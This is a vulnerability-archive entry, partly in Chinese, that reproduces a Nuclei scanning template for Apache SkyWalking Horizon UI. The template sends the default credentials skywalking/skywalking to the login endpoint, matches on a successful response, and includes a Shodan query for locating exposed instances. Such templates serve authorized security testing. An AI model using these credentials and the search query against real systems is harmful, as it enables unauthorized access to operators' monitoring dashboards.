---
title: 'apache-skywalking-default-login: Apache SkyWalking Horizon UI - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: skywalking
published: '2026-10-15'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-skywalking-default-login.yaml
biupoc_url: https://poc.biu.life/ti/0TrNxpsE2Rq0uyzBS1mQs0A_zlfdrWKNRQlRdFjd3vl83igw4HA3vzXdA2PHj4GjpZhfebeQfgtA80pkEFAlPq_CWpwfcY4YVcuFVAqRt92APWat2jdbYg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-skywalking-default-login.yaml
---

# apache-skywalking-default-login: Apache SkyWalking Horizon UI - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0TrNxpsE2Rq0uyzBS1mQs0A_zlfdrWKNRQlRdFjd3vl83igw4HA3vzXdA2PHj4GjpZhfebeQfgtA80pkEFAlPq_CWpwfcY4YVcuFVAqRt92APWat2jdbYg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：skywalking
- **收录日期**：2026-10-15
- **PoC 状态**：Public

## 描述

Apache SkyWalking next-generation UI (Horizon). An attacker can execute unauthorized operations.

## PoC

```yaml
id: apache-skywalking-default-login

info:
  name: Apache SkyWalking Horizon UI - Default Login
  author: icarot
  severity: high
  description: |
    Apache SkyWalking next-generation UI (Horizon). An attacker can execute unauthorized operations.
  reference:
    - https://github.com/apache/skywalking-horizon-ui
  metadata:
    max-request: 1
    vendor: apache
    product: skywalking
    shodan-query: title:"SkyWalking Horizon UI"
  tags: apache,skywalking-horizon-ui,default-login

http:
  - raw:
      - |
        POST /api/auth/login HTTP/1.1
        Host: {{Hostname}}
        content-type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - skywalking
      password:
        - skywalking

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"username":"skywalking"'
          - '"authSource":'
          - '"roles":'
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a00473045022043c28c675fe86c52da9cd70ad1a15b0036d9707fd49ad860cc5347a59ab9a2af022100ab5f09f3f4b972b9996804e1966eaf8b2ebecf671a233467f8648261e4e95850:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-skywalking-default-login-apache-skywalking-horizon-ui-default-login.yaml`](../../pocs/2026/2026_apache-skywalking-default-login-apache-skywalking-horizon-ui-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-skywalking-default-login.yaml
